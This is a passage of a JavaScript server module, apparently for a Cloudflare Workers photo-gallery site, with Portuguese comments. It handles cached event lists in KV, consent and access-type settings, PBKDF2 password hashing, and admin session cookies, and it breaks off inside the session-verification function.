import { dataSecurityHeaders, sanitizeFilename } from './security.js';
import { NOSCRIPT_SWEEP_ALERT_COOLDOWN_SECS, DOMINIOS_DE_ALBUM, EMAIL_TETO_DIA, EMAIL_RESERVA_ALERTAS, PEDIDO_PRAZO_DIAS, PEDIDO_PRAZO_MENOR_DIAS } from './config.js';
import { FONTS } from './content/fonts.js';
import { leVersionado, gravaVersionado } from './gravacao.js';

/**
 * Um projeto como ele vive no KV. Índice aberto de propósito: a forma real é
 * validada na LEITURA (`parseEvents`), não aqui — o valor pode vir de um
 * restore de backup ou edição manual, e validar na porta seria 500 na galeria
 * inteira.
 * @typedef {Record<string, any>} Evento
 */
/**
 * Bindings do wrangler.toml mais os segredos de `wrangler secret put`.
 * Segredos são opcionais porque a ausência é um estado real e tratado —
 * `auditSite()` acusa cada falta e o site continua entregando foto (ver
 * SIGNING_SECRET no wrangler.toml).
 * @typedef {{
 *   FOTOS: KVNamespace,
 *   COUNTER: DurableObjectNamespace<import('./counters.js').Counter>,
 *   RATELIMIT: DurableObjectNamespace<import('./counters.js').RateLimiter>,
 *   CONSENT_DB?: D1Database,
 *   PERF?: { writeDataPoint: (d: any) => void },
 *   ADMIN_PASSWORD?: string,
 *   TURNSTILE_SECRET_KEY?: string,
 *   RESEND_API_KEY?: string,
 *   ADMIN_EMAIL?: string,
 *   SIGNING_SECRET?: string,
 *   CF_ANALYTICS_TOKEN?: string,
 *   KUMA_PUSH_URL?: string,
 *   GOOGLE_DRIVE_API_KEY?: string,
 *   GOOGLE_OAUTH_CLIENT_ID?: string,
 *   GOOGLE_OAUTH_CLIENT_SECRET?: string,
 *   GOOGLE_OAUTH_REFRESH_TOKEN?: string,
 *   AWS_ACCESS_KEY_ID?: string,
 *   AWS_SECRET_ACCESS_KEY?: string,
 *   AWS_REGION?: string,
 *   ROSTO_INDEXADOR_TOKEN?: string,
 *   GH_ACTIONS_TOKEN?: string,
 *   WORKERS_PLANO?: string,
 *   CF_VERSION_METADATA?: WorkerVersionMetadata,
 *   AMBIENTE?: string,
 *   INDEXNOW?: string,
 *   PREVIA_EMAIL?: string,
 *   FOTOS_R2?: R2Bucket,
 *   R2_LIMITE_GB?: string,
 *   CAPAS_NO_SITE?: string,
 * }} Env
 */

/**
 * Esta requisição está numa PRÉVIA de PR? (`AMBIENTE = "previa"`, que só o
 * bloco [previews] do wrangler.toml declara — produção não tem a variável.)
 * A camada da prévia inteira está em src/previa.js; mora aqui só esta
 * pergunta, que o e-mail (corpoResend) também faz.
 * @param {{ AMBIENTE?: string } | null | undefined} env
 */
export function ehPrevia(env) {
  return !!env && env.AMBIENTE === 'previa';
}

/**
 * Um pedido de remoção / mensagem de suporte, como lido do KV. Índice aberto
 * pelo mesmo motivo de `Evento`: pode vir de um restore.
 * @typedef {Record<string, any>} Pedido
 */


/** @type {any[]|null} */
let _cache = null;
let _cacheAt = 0;
const CACHE_TTL = 30_000;
// O KV tem o próprio cache em cada local da Cloudflare (60 s por padrão): uma
// escrita feita em outro local só aparece aqui quando ele vence. 30 s é o
// mínimo aceito (desde jan/2026). Somado aos 30 s do cache do isolate, uma
// mudança do painel chega a qualquer visitante em até 1 min, que é o que o
// toast do painel promete. Vale para o que o site público lê e também para a
// sessão do painel e o corte de sessões.
const KV_CACHE_TTL_S = 30;
// Abort outbound transactional-email calls if Resend hangs, so a slow upstream
// never holds the request past this budget.
const EMAIL_TIMEOUT_MS = 10_000;
// Minimum gap between unhandled-exception alert emails — a single global
// cooldown (not per-error-type) so an incident that throws repeatedly can't
// flood the inbox; still frequent enough that a real outage is noticed fast.
const ERROR_ALERT_COOLDOWN_SECS = 900;
/** @type {{ env: Env, em: number } | null} */
let ultimoAlertaDeErro = null;

// Terms of Service version (the "Atualizada em" date, YYYY-MM-DD). Bump whenever the
// Terms text changes — every image-use consent record pins the version the visitor
// accepted, so old acceptances stay tied to the exact text they agreed to.
export const TERMS_VERSION = '2026-12-26';

// A data da Política de Privacidade (AAAA-MM-DD): mudou o texto dela, mude aqui.
// Um lugar só: escrita em privacy.js e de novo em legal.js, a Central dizia
// "23 de dezembro" com a política já em 24 (6.18.4).
export const PRIVACY_UPDATED = '2026-12-26';

// Exact wording of the consent the visitor ticks before Drive access. Stored verbatim
// with each consent record (the client echoes it back) for non-repudiation.
export const CONSENT_LABEL = 'Li e aceito os Termos de Uso e autorizo o uso da minha imagem conforme descrito neles.';

// Access categories for a project. Drives which self-declaration the gateway requires
// before unlocking the Drive link, and is recorded with each consent. 'public' is the
// default for legacy events with no accessType set.
// 'aprovacao' (v6.3.0, src/acesso.js): o evento só para quem foi aprovado —
// a pessoa pede com o nome e uma selfie, o dono ou a editora aprovam. É o
// único tipo que de fato barra (os outros são consentimento, não sigilo).
export const ACCESS_TYPES = ['public', 'private', 'family', 'aprovacao'];

// Per-category self-declarations the visitor must additionally tick (on top of the Terms)
// before the Drive link unlocks, for 'family' and 'private' projects. Stored verbatim with
// each consent record for non-repudiation — the canonical source, like CONSENT_LABEL.
// 'public' has no extra declaration (Terms acceptance only).
//
// O modelo é consentimento, não sigilo (#146): a caixa registra o uso
// combinado, não barra ninguém — o link do Drive, depois de liberado, abre
// para quem o tiver. Por isso o texto diz o que o álbum é e o que a pessoa
// reconhece sobre o uso, sem pedir que ela "declare ser" alguém: até a v2.0,
// "Declaro ser membro da família" lia, para um convidado leigo, como uma senha.
// Cada registro guarda o texto que a pessoa viu; os antigos continuam com o
// antigo.
export const ACCESS_DECLARATIONS = {
  family:  'Este é um álbum de família: reconheço que as imagens são de uso estritamente particular e doméstico.',
  private: 'Este é um álbum de quem participou do evento: reconheço que o material é para meu uso pessoal e não deve ser comercializado.',
};

// True for 'private'/'family' events — a self-declaration gate on top of the
// Terms, not a confidentiality ACL (a Drive link, once released, is
// anyone-with-the-link like any other). Used to keep these events out of
// search-engine indexing (sitemap.xml, X-Robots-Tag) in src/index.js and to
// flag the card preview in src/ui/event.js — one predicate, not a copy per
// caller (ver TODO.md, "Regras vivas" → "regra escrita duas vezes").
/** @param {Evento} event */
export function isRestrictedAccess(event) {
  return event.accessType === 'private' || event.accessType === 'family';
}

// O evento só para aprovados (v6.3.0). NÃO é "restrito" no sentido acima: lá
// é a declaração do portão do Drive; aqui não há portão do Drive nenhum, e a
// busca pelo rosto funciona lá dentro. Fecha as fotos pela regra única
// (albumAbertoAoPublico), e quem entra é decidido em podeVerGaleria.
/** @param {Evento | undefined | null} event */
export function exigeAprovacao(event) {
  return !!event && event.accessType === 'aprovacao';
}

// O pedido com aprovação (src/acesso.js) ligado: o evento só para aprovados
// (Entre Nós) OU qualquer projeto com o método "Aprovação" do controle de
// acesso (#136, src/controle.js). É o que decide se o pedido, a página de quem
// aprova e o cookie de acesso existem para o projeto; o que o evento só para
// aprovados TEM A MAIS (cartão com cadeado no álbum, página fora do ar) segue
// em exigeAprovacao.
/** @param {Evento | undefined | null} event */
export function aprovacaoLigada(event) {
  return !!event && (event.accessType === 'aprovacao' || /** @type {any} */ (event).controleAprovacao === true);
}

// Nome no registro de consentimento de um álbum restrito aberto SEM o
// Turnstile (#146): nesse caminho ele é obrigatório, para o registro não sair
// anônimo. Não dá para conferir se é verdadeiro; dá para exigir que pareça um
// nome: 2+ caracteres, ao menos uma letra. A página tem a mesma regra, para
// só pedir o link quando ele vai passar (src/ui/event.js, nomeOk) — as duas
// cópias estão presas por um teste de par em tests/drive-gate.test.js.
export const NOME_CONSENTIMENTO_MIN = 2;
/** @param {unknown} v */
export function nomeDeConsentimento(v) {
  const s = String(v ?? '').trim();
  return s.length >= NOME_CONSENTIMENTO_MIN && /\p{L}/u.test(s);
}

// Cópia de sobrevivência da lista de eventos, via Cache API. KV é a única
// dependência no caminho crítico (sem lista de eventos não há slug, evento ou
// link do Drive) — uma queda de LEITURA do KV derrubava galeria, página do
// projeto e portão do Drive de uma vez, com 500.
//
// Cache API: grátis, sem cota de escrita, vive no colo (não no isolate) e por
// isso sobrevive à troca de isolate — o buraco que o cache de módulo não
// cobre. Não é fonte de verdade, pode ser despejada a qualquer momento, mas
// como último recurso antes do 500 é do tamanho certo do problema.
const EVENTS_CACHE_KEY = 'https://fotos.invalid/__events'; // Cache API exige chave http(s)
// 7 dias: não é "por quanto tempo o dado vale", é "por quanto tempo ainda
// prefiro dado velho a um 500" — mais que qualquer queda de KV plausível.
const EVENTS_CACHE_TTL_S = 7 * 24 * 3600;
/** @type {string|null} */
let _mirroredRaw = null;

function cacheStore() {
  // Ausente no vitest e fora do runtime Workers — função inteira é best-effort.
  return (typeof caches !== 'undefined' && caches && caches.default) || null;
}

// Só grava quando o valor MUDOU: reescrever a cada leitura gastaria CPU do
// isolate à toa no caminho de resposta.
/**
 * @param {string} raw
 */
async function mirrorEvents(raw) {
  const store = cacheStore();
  if (!store || typeof raw !== 'string' || raw === _mirroredRaw) return;
  try {
    await store.put(EVENTS_CACHE_KEY, new Response(raw, {
      headers: { 'Content-Type': 'application/json', 'Cache-Control': `max-age=${EVENTS_CACHE_TTL_S}` },
    }));
    _mirroredRaw = raw;
  } catch (e) {
    console.error('events mirror write failed', e);
  }
}

async function readMirroredEvents() {
  const store = cacheStore();
  if (!store) return null;
  try {
    const hit = await store.match(EVENTS_CACHE_KEY);
    return hit ? await hit.text() : null;
  } catch (e) {
    console.error('events mirror read failed', e);
    return null;
  }
}

// Entra no registro de degradações central. healthz decide `kv` pela própria
// leitura (fresh, nunca cai para cópia) e não por este estado de módulo —
// compartilhado entre requisições concorrentes, o que já causou um
// falso-negativo ali (healthz via `kv:false` por uma queda de outra requisição).
/**
 * @param {string} source
 */
function noteEventsFallback(source) {
  noteDegraded(
    'lista de projetos vindo de cópia',
    `KV de leitura fora; servindo da ${source}. Edições feitas agora podem não chegar ao visitante até o KV voltar`
  );
}

/** `events` existe no KV mas não é uma lista JSON. O roteador responde 503. */
export class EventosIlegiveis extends Error {
  constructor() {
    super('a lista de projetos gravada no banco está ilegível; nada foi gravado. Corrija a chave "events" no KV (ou apague-a e restaure um backup)');
    this.name = 'EventosIlegiveis';
  }
}

// Mesma validação de forma para o valor do KV e o da cópia — duas versões
// disso divergiriam, e a cópia é o caminho que ninguém exercita no dia a dia.
// `estrito` (leitura que pode virar gravação): valor ilegível LANÇA, porque a
// lista vazia seria gravada por cima de todos os projetos. O visitante segue
// recebendo [].
/**
 * @param {string|null|undefined} data
 * @param {boolean} [estrito]
 * @returns {Evento[]}
 */
function parseEvents(data, estrito = false) {
  if (data === null || data === undefined) return [];
  let parsed = null;
  try { parsed = JSON.parse(data); } catch { /* cai no teste abaixo */ }
  if (Array.isArray(parsed)) return parsed.filter(e => e && typeof e === 'object' && !Array.isArray(e));
  if (estrito) {
    noteDegraded('lista de projetos ilegível', 'a chave "events" do KV não é uma lista JSON; gravações recusadas');
    throw new EventosIlegiveis();
  }
  return [];
}

/** De que versão gravada saiu cada lista lida com `fresh` (ver src/gravacao.js). @type {WeakMap<object, import('./gravacao.js').Versao>} */
const _versaoDaLista = new WeakMap();

// fresh=true bypasses the isolate-local cache — required on admin reads and
// any read-modify-write, where 30 s of staleness could clobber another
// isolate's recent save. O cache do KV em cada local também atrasa até 30 s:
// por isso a leitura `fresh` confere a versão num Durable Object.
/**
 * @param {Env} env
 * @param {boolean} [fresh]
 * @param {{ soKv?: boolean }} [o] `soKv`: só o KV, sem a conferência de versão. É do healthz, que mede o KV e não grava nada
 * @returns {Promise<Evento[]>}
 */
export async function getEvents(env, fresh = false, o = {}) {
  const now = Date.now();
  if (!fresh && _cache && now - _cacheAt < CACHE_TTL) return comLancamentos(_cache, now);

  let data;
  /** @type {import('./gravacao.js').Versao | null} */
  let versao = null;
  try {
    if (fresh && !o.soKv) ({ texto: data, versao } = await leVersionado(env, 'events', { cacheTtl: KV_CACHE_TTL_S, nota: noteDegraded }));
    else data = await env.FOTOS.get('events', { cacheTtl: KV_CACHE_TTL_S });
  } catch (e) {
    // `fresh` NUNCA cai para a cópia: quem pede fresh é admin ou
    // read-modify-write, onde dado velho não degrada com elegância — o
    // `saveEvents` seguinte gravaria a lista antiga por cima, apagando tudo
    // que mudou desde a cópia. Falhar aqui custa um erro ao dono; a
    // alternativa custa os projetos.
    if (fresh) throw e;

    // Caminho de VISITANTE, onde lista velha ainda entrega a foto certa.
    // Do mais novo ao mais velho:
    if (_cache) {
      // Cache do isolate, mesmo vencido — velho por 30s continua certo.
      noteEventsFallback('cache do isolate');
      console.error('KV read failed; serving events from the isolate cache', e);
      return comLancamentos(_cache, now);
    }
    // Cópia na Cache API: salva um isolate FRIO, o caso comum numa queda.
    const mirrored = await readMirroredEvents();
    if (mirrored !== null) {
      noteEventsFallback('cópia na Cache API');
      console.error('KV read failed; serving events from the cache mirror', e);
      _cache = parseEvents(mirrored);
      _cacheAt = now;
      lembraFilhos(_cache);
      return comLancamentos(_cache, now);
    }
    // Sem cópia, propaga: devolver [] viraria "site sem projeto nenhum" — 404
    // em tudo, `ok:true` no healthz. Mentir sobre não ter dado é pior.
    throw e;
  }

  // Single choke point for shape validation: every caller reads through here,
  // so a corrupted `events` value (bad restore, truncated write) can't throw
  // on `e.visible`/`e.slug` and 500 the whole public site.
  _cache = parseEvents(data, fresh);
  _cacheAt = now;
  lembraFilhos(_cache);
  // Espelha o texto cru, não o objeto filtrado: a validação de forma precisa
  // acontecer de novo na leitura da cópia também.
  if (typeof data === 'string') await mirrorEvents(data);
  // Lançamento marcado que já venceu: ver comLancamentos.
  if (!fresh) return comLancamentos(_cache, now);
  // Quem pede `fresh` mexe na lista antes de gravar. Ela é dele, não a do cache:
  // com a mesma, uma gravação recusada deixava os visitantes deste isolate vendo
  // por até 30 s uma mudança que nunca foi salva.
  const sua = comLancamentos(parseEvents(data, true), now);
  if (versao) _versaoDaLista.set(sua, versao);
  return sua;
}

/**
 * Grava a lista inteira. Lança MudouNoMeio, sem gravar nada, se outra mudança
 * foi gravada depois que `events` foi lida (ver src/gravacao.js): o roteador
 * refaz o pedido.
 * @param {Env} env
 * @param {Evento[]} events a lista que getEvents(env, true) devolveu, mudada
 * @param {object} [o]
 * @param {Evento[]} [o.base] de que lista `events` partiu, quando é outra (o restore monta uma nova)
 * @param {() => Promise<Response | null>} [o.antes] o que precisa ir para o banco antes da lista, com a vez de gravar já garantida. Devolvendo uma resposta, a lista não é gravada
 * @returns {Promise<Response | null>} a resposta de `antes`, ou null com a lista gravada
 */
export async function saveEvents(env, events, { base = events, antes } = {}) {
  let raw = '';
  /** @type {Response | null} */
  let parou = null;
  const { gravou, versao } = await gravaVersionado(env, 'events', _versaoDaLista.get(base), async () => {
    parou = antes ? await antes() : null;
    if (parou) return null;
    raw = JSON.stringify(events);
    return raw;
  }, noteDegraded);
  if (!gravou) return parou;
  _versaoDaLista.set(events, versao);
  // Cache do isolate e cópia só DEPOIS do KV aceitar, e pelo mesmo motivo: um
  // valor que não chegou a ser gravado não pode ser servido como se fosse a
  // lista. O cache era atualizado antes do `put` — com a escrita recusada (cota
  // estourada), o painel mostrava o erro e os visitantes deste isolate viam por
  // até 30 s um projeto que nunca existiu no KV. A regra já estava escrita aqui
  // para a cópia; faltava valer para o cache.
  _cache = events;
  _cacheAt = Date.now();
  lembraFilhos(events);
  await mirrorEvents(raw);
  return null;
}

// Categories are user-managed (created/deleted from the dashboard) and stored
// as a flat list of display names under the KV key `categories`. Until the
// owner changes anything, these defaults apply.
export const DEFAULT_CATEGORIES = ['Formatura', 'Casamento', 'Ensaio', 'Evento', 'Outro'];
export const MAX_CATEGORIES = 30;
export const MAX_CATEGORY_LEN = 40;

// Falha de LEITURA propaga, de propósito: todo chamador é rota de admin que
// pode GRAVAR a lista de volta (criar categoria, restore) — cair para os
// defaults apagaria para sempre as categorias do dono. Valor corrompido, sim,
// cai para os defaults: nada ali para preservar, e a próxima gravação conserta.
/**
 * @param {Env} env
 */
export async function getCategories(env) {
  const data = await env.FOTOS.get('categories');
  if (!data) return [...DEFAULT_CATEGORIES];
  try {
    const arr = JSON.parse(data);
    if (!Array.isArray(arr)) return [...DEFAULT_CATEGORIES];
    // Os MESMOS tetos da escrita, aplicados de novo na leitura. Não é
    // redundância: `handleCreateCategory` valida o que ele grava, mas o valor
    // pode ter vindo de um restore de backup ou de uma edição manual no painel
    // da Cloudflare — os dois caminhos que não passam por handler nenhum. Sem
    // isto, uma lista de dez mil nomes de dez mil caracteres é renderizada
    // inteira em cada `<option>` do painel, três vezes por página.
    //
    // Recorta em vez de recusar: categoria demais ainda é dado do dono, e
    // devolver os defaults apagaria as boas junto com as ruins.
    return arr
      .filter(c => typeof c === 'string' && c.trim())
      .map(c => c.slice(0, MAX_CATEGORY_LEN))
      .slice(0, MAX_CATEGORIES);
  } catch {
    return [...DEFAULT_CATEGORIES];
  }
}

/**
 * @param {Env} env
 * @param {string[]} cats
 */
export async function saveCategories(env, cats) {
  await env.FOTOS.put('categories', JSON.stringify(cats));
}

// Selo de agenda (#211): uma frase curta ("Agendando para janeiro/2027") que
// o dono edita no painel e aparece no topo da galeria e da /sobre. Custo de
// cota: uma escrita quando o dono salva, nenhuma por visitante; a leitura tem
// o mesmo cache de 30 s por isolate da lista de eventos.
//
// Nunca lança. O selo é enfeite, e a galeria é o site: uma falha de leitura
// aqui não pode virar 500 na home. Sem valor lido, o selo some (ou fica o
// último que este isolate viu), e o resto da página sai igual.
export const AGENDA_MAX_LEN = 80;
/** @type {string|null} */
let _agenda = null;
let _agendaAt = 0;

/**
 * Uma linha, sem espaço sobrando, no teto. Vale para o que entra pelo painel
 * e para o que sai do KV (que pode ter sido editado à mão no painel da
 * Cloudflare).
 * @param {unknown} v
 */
export function limpaAgenda(v) {
  return typeof v === 'string' ? v.replace(/\s+/g, ' ').trim().slice(0, AGENDA_MAX_LEN) : '';
}

/**
 * @param {Env} env
 * @param {boolean} [fresh] ignora o cache do isolate (o painel)
 * @returns {Promise<string>}
 */
export async function getAgenda(env, fresh = false) {
  const now = Date.now();
  if (!fresh && _agenda !== null && now - _agendaAt < CACHE_TTL) return _agenda;
  try {
    _agenda = limpaAgenda(await env.FOTOS.get('agenda', { cacheTtl: KV_CACHE_TTL_S }));
    _agendaAt = now;
    return _agenda;
  } catch (e) {
    console.error('agenda: leitura do KV falhou; selo omitido', e);
    return _agenda ?? '';
  }
}

/**
 * Texto vazio apaga a chave: "sem selo" não ocupa espaço nem precisa de
 * leitura especial.
 * @param {Env} env
 * @param {string} texto já passado por limpaAgenda()
 */
export async function saveAgenda(env, texto) {
  if (texto) await env.FOTOS.put('agenda', texto);
  else await env.FOTOS.delete('agenda');
  _agenda = texto;
  _agendaAt = Date.now();
}

// Lembrete de backup (Ajustes → Dados): a hora em que o painel entregou o
// último arquivo, em ISO. Não há backup automático, e o que o dono vê é "há N
// dias" — a conta é do navegador, por dia de São Paulo. O instante é o da
// ENTREGA: o servidor não sabe se o arquivo foi salvo, só que saiu.
export const BACKUP_ULTIMO_KEY = 'backup:ultimo';

// O valor vai para dentro de uma página, então só passa a forma que NÓS
// gravamos (toISOString); qualquer outra coisa conta como "nunca". O instante
// de volta tem de dar o mesmo texto: 31/02 o Date "corrige" para março em
// silêncio, e o lembrete mostraria uma data que ninguém gravou.
/**
 * @param {unknown} v
 * @returns {string|null}
 */
export function limpaBackupUltimo(v) {
  if (typeof v !== 'string') return null;
  const m = /^(\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2})(?:\.\d{1,3})?Z$/.exec(v);
  const t = m ? Date.parse(v) : NaN;
  return m && Number.isFinite(t) && new Date(t).toISOString().startsWith(m[1]) ? v : null;
}

// Nunca lança: o lembrete é enfeite, e uma leitura que falha não pode virar
// "painel indisponível" — sai como se nunca tivesse havido backup, e a falha
// vai para o healthz.
/**
 * @param {Env} env
 * @returns {Promise<string|null>}
 */
export async function getUltimoBackup(env) {
  try {
    return limpaBackupUltimo(await env.FOTOS.get(BACKUP_ULTIMO_KEY, { cacheTtl: KV_CACHE_TTL_S }));
  } catch (e) {
    noteKvFailure('leitura', e, 'último backup');
    return null;
  }
}

// Uma escrita por download. Nunca rejeita: quem chama a entrega a `waitUntil`
// (ou a aguarda), e a recusa do KV — a cota de 1000/dia — vira aviso no healthz
// em vez de derrubar um download que já está pronto.
/**
 * @param {Env} env
 * @returns {Promise<void>}
 */
export async function registraUltimoBackup(env) {
  try {
    await env.FOTOS.put(BACKUP_ULTIMO_KEY, new Date().toISOString());
  } catch (e) {
    noteKvFailure('escrita', e, 'registro do último backup');
  }
}


/**
 * @param {string} hex
 */
function hexToBytes(hex) {
  const arr = new Uint8Array(hex.length / 2);
  for (let i = 0; i < arr.length; i++) arr[i] = parseInt(hex.slice(i * 2, i * 2 + 2), 16);
  return arr;
}

/**
 * @param {Uint8Array} u8
 */
function bytesToHex(u8) {
  return Array.from(u8).map(b => b.toString(16).padStart(2, '0')).join('');
}

/**
 * SHA-256 de um texto, em hexadecimal minúsculo.
 * @param {string} s
 */
export async function sha256Hex(s) {
  const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(s));
  return bytesToHex(new Uint8Array(buf));
}

/**
 * @param {string} a
 * @param {string} b
 */
export function timingSafeEqual(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  if (a.length !== b.length) return false;
  let diff = 0;
  for (let i = 0; i < a.length; i++) diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return diff === 0;
}

// 100k mede ~50 ms de CPU. O portão real é o smoke test (scripts/smoke.sh):
// estourar o orçamento de CPU do Worker MATA a requisição, e o POST de login
// deixa de voltar 302. (Não há número a vigiar: o Workers congela Date.now()
// durante a execução, e o antigo `hashMs` do healthz era zero por construção.)
// Stored hashes embed their own iteration count, so raising this never
// breaks existing credentials.
/**
 * @param {string} password
 * @param {string} [saltHex]
 * @param {number} [iterations]
 */
export async function hashPassword(password, saltHex, iterations = 100_000) {
  const enc = new TextEncoder();
  const salt = saltHex
    ? hexToBytes(saltHex)
    : crypto.getRandomValues(new Uint8Array(16));
  const key = await crypto.subtle.importKey('raw', enc.encode(password), 'PBKDF2', false, ['deriveBits']);
  const bits = await crypto.subtle.deriveBits(
    { name: 'PBKDF2', hash: 'SHA-256', salt, iterations },
    key, 256
  );
  return `pbkdf2:${iterations}:${bytesToHex(salt)}:${bytesToHex(new Uint8Array(bits))}`;
}

/**
 * @param {string} password
 * @param {string|null|undefined} stored
 */
export async function verifyPassword(password, stored) {
  if (!stored) return false;
  if (!stored.startsWith('pbkdf2:')) {
    // Legacy SHA-256 path — only active during the first login after migration
    const enc = new TextEncoder();
    const buf = await crypto.subtle.digest('SHA-256', enc.encode(password));
    return timingSafeEqual(bytesToHex(new Uint8Array(buf)), stored);
  }
  const [, rawIterations, saltHex] = stored.split(':');
  const iterations = parseInt(rawIterations, 10);
  // Hash ilegível não pode virar EXCEÇÃO: `deriveBits` recusa uma contagem de
  // iterações não inteira/positiva, e um `admin_password` corrompido lançaria
  // de dentro do login — 500 em vez de "senha incorreta", escondendo a causa e
  // pulando o redirect que conta a tentativa. Teto do outro lado: a contagem
  // vem do próprio registro, e um valor absurdo estouraria CPU do Worker a
  // cada tentativa — DoS sobre a única porta de entrada do painel.
  if (!Number.isInteger(iterations) || iterations < 1 || iterations > 1_000_000) return false;
  if (typeof saltHex !== 'string' || !/^[0-9a-f]+$/.test(saltHex) || saltHex.length % 2 !== 0) return false;
  const candidate = await hashPassword(password, saltHex, iterations);
  return timingSafeEqual(candidate, stored);
}

export function generateToken() {
  const bytes = new Uint8Array(32);
  crypto.getRandomValues(bytes);
  return Array.from(bytes).map(b => b.toString(16).padStart(2, '0')).join('');
}

// ---------------------------------------------------------------------------
// Sessão do painel
// ---------------------------------------------------------------------------
// Prefixo `__Host-`: o browser só aceita gravá-lo com Secure, Path=/ e SEM
// Domain — nenhum outro host de lucafchala.com (subdomínio comprometido,
// CNAME de terceiro) consegue definir ou sobrescrever este cookie. Cobre a
// fixação de sessão por vizinho de domínio que SameSite=Strict sozinho não pega.
//
// O nome antigo (`session`) não é mais lido nem gravado.
export const SESSION_COOKIE = '__Host-session';
export const SESSION_TTL_SECS = 86400;     // teto absoluto: 24 h, como antes
export const SESSION_IDLE_SECS = 7200;     // 2 h sem uso encerram a sessão
const SESSION_REFRESH_SECS = 600;          // só reescreve o "lastSeen" a cada 10 min

// Marcador de revogação (ver `encerraOutrasSessoes`): "toda sessão aberta antes
// de `antes` morre, menos a de quem pediu". Mora numa chave própria, e não em
// cada registro, por causa do KV: ele é eventualmente consistente, e um
// apagamento só chega a outro local da Cloudflare quando o cache de lá vence.
// Nessa janela o aparelho revogado ainda é aceito — e, se a renovação do
// `lastSeen` (a cada 10 min) cair nela, o `put` do verifySession RESSUSCITA o
// registro apagado, por mais 24 h. O registro ressuscitado guarda o `createdAt`
// antigo, então o marcador o derruba assim que chega ao local: a janela cai de
// "até 24 h" para o cacheTtl da leitura (30 s, o mínimo do KV).
export const CORTE_DE_SESSOES_KEY = 'admin_sessions_corte';
// Passadas 25 h, toda sessão anterior ao corte já estourou o teto de 24 h por
// si, e o marcador não tem mais o que cortar.
const CORTE_TTL_SECS = SESSION_TTL_SECS + 3600;
// Relógios de locais diferentes divergem em milissegundos. Um `antes` mais de
// 1 min À FRENTE de agora não é divergência, é lixo — e valeria contra a sessão
// que o dono abrir depois, trancando-o fora do painel por até 25 h.
const CORTE_FUTURO_MAX_MS = 60_000;

/**
 * @param {string} token
 * @param {{ clear?: boolean }} [opts]
 */
export function sessionCookie(token, { clear = false } = {}) {
  const base = `${SESSION_COOKIE}=${clear ? '' : token}; Path=/; HttpOnly; Secure; SameSite=Strict`;
  return clear ? `${base}; Max-Age=0` : `${base}; Max-Age=${SESSION_TTL_SECS}`;
}

// ÚNICO lugar que decide qual token o pedido está apresentando. É uma função,
// e não um regex repetido em cada chamador, porque já divergiu: com os dois
// nomes de cookie, logout e troca de senha liam o `session=` legado (que um
// vizinho de domínio consegue gravar) e revogavam a sessão errada.
/**
 * @param {string} cookies conteúdo cru do cabeçalho `Cookie`
 * @returns {string|null} o token de 64 hexadecimais, ou null se não houver
 */
export function sessionTokenFromCookie(cookies) {
  if (typeof cookies !== 'string' || !cookies) return null;
  // Só o `__Host-session` (#197). O `session=` legado era reserva até 2026-08;
  // toda sessão tem teto de 24 h, então nenhuma legítima nesse formato existe
  // mais — e ele é justamente o nome que um vizinho de domínio consegue
  // plantar. O login e o logout ainda o APAGAM (Max-Age=0), mais um release.
  const match = cookies.match(/(?:^|;\s*)__Host-session=([a-f0-9]{64})/);
  return match ? match[1] : null;
}

/**
 * @param {Request} request
 * @returns {string|null}
 */
export function sessionTokenFromRequest(request) {
  return sessionTokenFromCookie(request.headers.get('Cookie') || '');
}

// Impressão grosseira do cliente. Só User-Agent: IP fica de fora porque
// celular troca de IP o tempo todo (4G/Wi-Fi) e amarrar a sessão a ele
// deslogaria o admin no meio de uma edição.
/**
 * @param {Request} request
 */
export function clientFingerprint(request) {
  const ua = request.headers.get('User-Agent') || '';
  let h = 2166136261; // FNV-1a de 32 bits: identificador curto, não é segredo
  for (let i = 0; i < ua.length; i++) {
    h ^= ua.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return (h >>> 0).toString(36);
}

/**
 * @param {Request} request
 */
export function sessionRecord(request) {
  const now = Date.now();
  return JSON.stringify({ v: 1, createdAt: now, lastSeen: now, fp: clientFingerprint(request) });
}

// Portão único de forma para `admin_session:*`, no mesmo padrão de
// `parseEvents`/`getCategories`: valida o registro INTEIRO de uma vez, não
// campo a campo dentro do chamador. Antes, um `lastSeen` de forma inesperada
// (string, objeto) simplesmente falhava o `typeof rec.lastSeen === 'number'`
// e o checador de inatividade era pulado em silêncio — a sessão degradava
// para "sem checagem de inatividade" em vez de ser recusada. Aqui qualquer
// campo fora da forma esperada derruba o registro inteiro.
/**
 * @param {string} raw
 * @returns {{createdAt: number, lastSeen?: number, fp?: string}|null}
 */
function parseSessionRecord(raw) {
  let rec;
  try { rec = JSON.parse(raw); } catch { return null; }
  if (!rec || typeof rec !== 'object' || Array.isArray(rec)) return null;
  if (typeof rec.createdAt !== 'number' || !Number.isFinite(rec.createdAt)) return null;
  if (rec.fp !== undefined && typeof rec.fp !== 'string') return null;
  if (rec.lastSeen !== undefined && (typeof rec.lastSeen !== 'number' || !Number.isFinite(rec.lastSeen))) return null;
  return rec;
}

// Marcador ausente = sem corte. Marcador ilegível TAMBÉM = sem corte, mas
// avisado: tratá-lo como corte total trancaria o dono fora do painel por causa
// de um valor corrompido, e calar deixaria a revogação de deixar de valer sem
// ninguém saber (o aviso fica em /api/healthz até o próximo "sair dos outros
// aparelhos" regravar a chave).
/**
 * @param {string|null} raw
 * @param {number} now
 * @returns {{ antes: number, exceto: string } | null}
 */
function parseCorte(raw, now) {
  if (raw === null || raw === undefined) return null;
  let c;
  try { c = JSON.parse(raw); } catch { c = null; }
  if (!c || typeof c !== 'object' || Array.isArray(c)
    || typeof c.antes !== 'number' || !Number.isFinite(c.antes) || c.antes > now + CORTE_FUTURO_MAX_MS
    || typeof c.exceto !== 'string' || !/^[0-9a-f]{64}$/.test(c.exceto)) {
    noteDegraded(
      'marcador de revogação de sessões ilegível',
      `${CORTE_DE_SESSOES_KEY} está fora da forma esperada e foi ignorado: a revogação de sessões pode não valer em outro local até "Sair dos outros aparelhos" regravá-lo`,
    );
    return null;
  }
  return { antes: c.antes, exceto: c.exceto };
}

// Encerra a sessão por TTL, inatividade, fingerprint trocado OU revogação
// (marcador de `encerraOutrasSessoes`) — antes era só uma comparação com a
// string 'valid', sem inatividade nem vínculo com o cliente que abriu a sessão.
/**
 * @param {Env} env
 * @param {Request} request
 */
export async function verifySession(env, request) {
  // Precedência do `__Host-` em `sessionTokenFromCookie()`, que é o leitor
